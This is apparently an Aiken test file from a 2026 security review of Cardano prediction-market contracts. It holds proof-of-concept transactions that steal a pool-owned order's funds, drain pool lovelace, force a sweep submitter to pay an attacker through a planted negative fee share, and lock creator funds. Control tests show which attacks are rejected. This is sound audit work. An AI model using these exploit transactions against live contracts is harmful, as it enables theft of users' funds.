//// Review of 2026-12-11: proof tests. Kept outside on-chain/ so `aiken check`
//// does not compile them; reports/review/2026-12-11.md says how to run them.
////
//// Composition. Each `poc_*` test passes when the reviewed code accepts a
//// transaction it arguably should not, or shows the composed behaviour
//// described in the review; `ctl_*` tests are controls.

use aiken/interval
use aiken/primitive/bytearray
use cardano/address.{Address, Script, VerificationKey}
use cardano/assets.{add, from_lovelace}
use cardano/transaction.{
  InlineDatum, Input, Output, OutputReference, Transaction, placeholder,
}
use order
use pool
use verdict/fixtures.{
  key_addr, market_id, open_market, outcome_hash, pool_hash, settings_name,
  settings_policy, tusd, tusd_policy,
}
use verdict/tokens.{yes_name}
use verdict/types.{
  Account, AssetClass, Creator, MarketDatum, PoolDatum, Protocol, SweepRole,
  SweepTag,
}
use verdict/venue.{Cancel, OrderDatum}
use verdict/vtest.{
  attacker_key, default_settings_ref, market_ref, min_ada, oref, output,
  pool_addr, pool_input, pool_output, pool_tx, positions, snapshot, tusd_value,
  tx_a, tx_c, unit,
}

fn run_pool(tx: Transaction) -> Bool {
  pool.pool.withdraw(
    outcome_hash,
    settings_policy,
    settings_name,
    Account { markets: [market_id] },
    Script(pool_hash),
    tx,
  )
}

fn sweep_tag(role: SweepRole) -> Data {
  let t: Data = SweepTag { market_id, role }
  t
}

// ===================================================================
// F1: SWEEP trusts any PoolDatum that names market m. A planted pool with
// a negative creator_share_bps makes protocol_cut > residual: the sweep is
// only valid if the SUBMITTER pays the difference to the planted fee address.
// The off-chain sweeper (verdict-cli market-sweep after Retire,
// stage-demo snapshotPools) takes the earliest pool's datum as the snapshot and
// sweepSplit() reproduces the same arithmetic, so the operator's wallet funds it.
// ===================================================================

fn planted(bps: Int) -> PoolDatum {
  PoolDatum {
    market_id,
    collateral: tusd(),
    // any value below the tx lower bound selects SWEEP mode
    claim_deadline: 0,
    fee_address: key_addr(attacker_key),
    creator: key_addr(attacker_key),
    creator_share_bps: bps,
  }
}

fn planted_input(bps: Int, q: Int) -> Input {
  vtest.input(oref(tx_a, 7), output(pool_addr(), tusd_value(q), planted(bps)))
}

/// Residual 100 tUSD base units; bps = -1_000_000 => creator_cut = -10_000,
/// protocol_cut = 10_100. The tx must pay 10_100 to the attacker: 10_000 of it
/// comes from the submitter's own wallet. Accepted.
test poc_f1_sweep_negative_share_makes_submitter_pay() {
  let tx =
    pool_tx(
      [planted_input(-1_000_000, 100)],
      [],
      [output(key_addr(attacker_key), tusd_value(10_100), sweep_tag(Protocol))],
      assets.zero,
      interval.after(1),
    )
  run_pool(tx)
}

/// Same with bps > 10_000: creator_cut exceeds the residual.
test poc_f1_sweep_share_above_100pct_makes_submitter_pay() {
  let tx =
    pool_tx(
      [planted_input(1_000_000, 100)],
      [],
      [output(key_addr(attacker_key), tusd_value(10_000), sweep_tag(Creator))],
      assets.zero,
      interval.after(1),
    )
  // protocol_cut = 100 - 10_000 = -9_900 (needs nothing), creator_cut = 10_000
  run_pool(tx)
}

/// Control: the planted pool cannot be mixed with a canonical pool (A28).
test poc_f1_control_planted_plus_canonical_rejected() fail {
  let md = open_market()
  let tx =
    pool_tx(
      [planted_input(-1_000_000, 100), pool_input(0, md, 5 * unit)],
      [],
      [output(key_addr(attacker_key), tusd_value(10_100), sweep_tag(Protocol))],
      assets.zero,
      interval.after(5_001),
    )
  run_pool(tx)
}

// ===================================================================
// F2: pool lovelace is not conserved. A K4 burn or a K10 merge may return
// the pool with only the ledger minimum; the rest goes to the submitter.
// ===================================================================

fn pool_with_ada(ix: Int, q: Int, lovelace: Int) -> Input {
  let md = open_market()
  vtest.input(
    oref(tx_a, ix),
    output(
      pool_addr(),
      from_lovelace(lovelace) |> add(tusd_policy, "tUSD", q),
      snapshot(md),
    ),
  )
}

fn pool_out_ada(q: Int, lovelace: Int) -> Output {
  output(
    pool_addr(),
    from_lovelace(lovelace) |> add(tusd_policy, "tUSD", q),
    snapshot(open_market()),
  )
}

test poc_f2_burn_set_takes_pool_lovelace() {
  let md = open_market()
  run_pool(
    pool_tx(
      [pool_with_ada(0, 3 * unit, 50_000_000)],
      [market_ref(md)],
      [pool_out_ada(2 * unit, 1_000_000)],
      positions(market_id, -1, -1),
      interval.before(4_000),
    ),
  )
}

test poc_f2_merge_takes_pool_lovelace() {
  let md = open_market()
  run_pool(
    pool_tx(
      [pool_with_ada(0, unit, 20_000_000), pool_with_ada(1, unit, 20_000_000)],
      [market_ref(md)],
      [pool_out_ada(2 * unit, 1_000_000)],
      assets.zero,
      interval.between(0, 4_000),
    ),
  )
}

// ===================================================================
// F3: an order owned by Script(pool) is cancellable by anyone. The same
// transaction runs the accountant in a mode anyone can reach (a pure burn of
// one token, or a merge with a planted dust pool), and the order's Cancel
// only checks that the pool withdrawal is present.
// ===================================================================

const order_hash: ByteArray =
  #"0d0d0d0d0d0d0d0d0d0d0d0d0d0d0d0d0d0d0d0d0d0d0d0d0d0d0d0d"

fn yes_class() -> AssetClass {
  AssetClass { policy: pool_hash, name: yes_name(market_id) }
}

/// A YES bid: 500 tUSD offered for YES, owned by the pool script.
fn pool_owned_bid() -> OrderDatum {
  OrderDatum {
    owner: Script(pool_hash),
    offer: tusd(),
    ask: yes_class(),
    price_num: 1,
    price_den: 1,
    min_fill: 1,
    valid_until: None,
    prev_input: None,
  }
}

const bid_ref: OutputReference =
  OutputReference { transaction_id: tx_c, output_index: 3 }

fn bid_input() -> Input {
  let d: Data = pool_owned_bid()
  Input {
    output_reference: bid_ref,
    output: Output {
      address: address.from_script(order_hash),
      value: from_lovelace(min_ada) |> add(tusd_policy, "tUSD", 500_000_000),
      datum: InlineDatum(d),
      reference_script: None,
    },
  }
}

/// Attacker tx: spends the bid with Cancel, pure-burns 1 YES it holds,
/// withdraws the pool credential, and pays the 500 tUSD to itself.
fn steal_by_pure_burn() -> Transaction {
  Transaction {
    ..placeholder,
    inputs: [bid_input()],
    outputs: [
      output(
        key_addr(attacker_key),
        tusd_value(500_000_000),
        // any datum; irrelevant
        0,
      ),
    ],
    mint: positions(market_id, -1, 0),
    withdrawals: [Pair(Script(pool_hash), 0)],
    validity_range: interval.everything,
  }
}

test poc_f3_pool_owned_order_cancelled_via_pure_burn() {
  let tx = steal_by_pure_burn()
  and {
    order.order.spend(#"00", Some(pool_owned_bid()), Cancel, bid_ref, tx),
    run_pool(tx),
  }
}

/// Same without holding any position: merge a planted dust canonical pool
/// into a real one (K10, delta >= 0) in the same tx.
test poc_f3_pool_owned_order_cancelled_via_merge() {
  let md = open_market()
  let tx =
    Transaction {
      ..placeholder,
      inputs: [bid_input(), pool_input(0, md, 3 * unit), pool_input(1, md, 0)],
      reference_inputs: [market_ref(md)],
      outputs: [
        pool_output(md, 3 * unit),
        output(key_addr(attacker_key), tusd_value(500_000_000), 0),
      ],
      withdrawals: [Pair(Script(pool_hash), 0)],
      validity_range: interval.between(0, 4_000),
    }
  and {
    order.order.spend(#"00", Some(pool_owned_bid()), Cancel, bid_ref, tx),
    run_pool(tx),
  }
}

// ===================================================================
// F4: K16 only lists the pool and outcome credentials. A market whose
// creator is the order script (or any script without a withdraw handler)
// passes K1; its sweep must then pay the creator share to the order address
// with a SweepTag datum, which `order` can never spend, and Retire can never
// be authorized.
// ===================================================================

test poc_f4_k1_accepts_creator_at_order_script() {
  let md =
    MarketDatum { ..open_market(), creator: address.from_script(order_hash) }
  run_pool(
    pool_tx(
      [],
      [market_ref(md), default_settings_ref()],
      [pool_output(md, unit + 5_000)],
      positions(market_id, 1, 1),
      interval.between(0, 900),
    ),
  )
}

// ===================================================================
// Blocked-attack controls (expected to be rejected).
// ===================================================================

/// Accountant naming two markets.
test ctl_two_markets_redeemer_rejected() fail {
  let md = open_market()
  pool.pool.withdraw(
    outcome_hash,
    settings_policy,
    settings_name,
    Account { markets: [market_id, #"00"] },
    Script(pool_hash),
    pool_tx(
      [pool_input(0, md, unit), pool_input(1, md, unit)],
      [market_ref(md)],
      [pool_output(md, 2 * unit)],
      assets.zero,
      interval.between(0, 4_000),
    ),
  )
}

/// Pool input of another market alongside market m's.
test ctl_foreign_market_pool_input_rejected() fail {
  let md = open_market()
  let other = MarketDatum { ..md, market_id: #"ff02030405060708091011121314151617181920212223242526272829303132" }
  run_pool(
    pool_tx(
      [pool_input(0, md, unit), pool_input(1, other, unit)],
      [market_ref(md)],
      [pool_output(md, unit)],
      positions(market_id, -1, -1),
      interval.between(0, 4_000),
    ),
  )
}

/// Market id truncation: an accountant redeemer naming only the leading 31
/// bytes of m covers m's position names (pure burn), but ACCOUNT needs a
/// beacon of that exact name, so it cannot touch m's pools.
test ctl_truncated_market_id_cannot_account() fail {
  let md = open_market()
  let short = bytearray_take31(market_id)
  pool.pool.withdraw(
    outcome_hash,
    settings_policy,
    settings_name,
    Account { markets: [short] },
    Script(pool_hash),
    pool_tx(
      [pool_input(0, md, 3 * unit)],
      [market_ref(md)],
      [pool_output(md, 2 * unit)],
      positions(market_id, -1, -1),
      interval.before(4_000),
    ),
  )
}

fn bytearray_take31(b: ByteArray) -> ByteArray {
  bytearray.take(b, 31)
}

test ctl_truncated_market_id_pure_burn_accepted() {
  pool.pool.withdraw(
    outcome_hash,
    settings_policy,
    settings_name,
    Account { markets: [bytearray_take31(market_id)] },
    Script(pool_hash),
    Transaction {
      ..placeholder,
      mint: positions(market_id, -1, 0),
      withdrawals: [Pair(Script(pool_hash), 0)],
    },
  )
}

// unused import silencers
test ctl_types() {
  let _a: Address = key_addr(attacker_key)
  let _v = VerificationKey(attacker_key)
  True
}

/// Control for F1: one base unit less than protocol_cut (10_100) is rejected,
/// so the accepted sweep really obliges the submitter to pay 10_100 for a
/// residual of 100.
test poc_f1_control_short_by_one_rejected() {
  !run_pool(
    pool_tx(
      [planted_input(-1_000_000, 100)],
      [],
      [output(key_addr(attacker_key), tusd_value(10_099), sweep_tag(Protocol))],
      assets.zero,
      interval.after(1),
    ),
  )
}
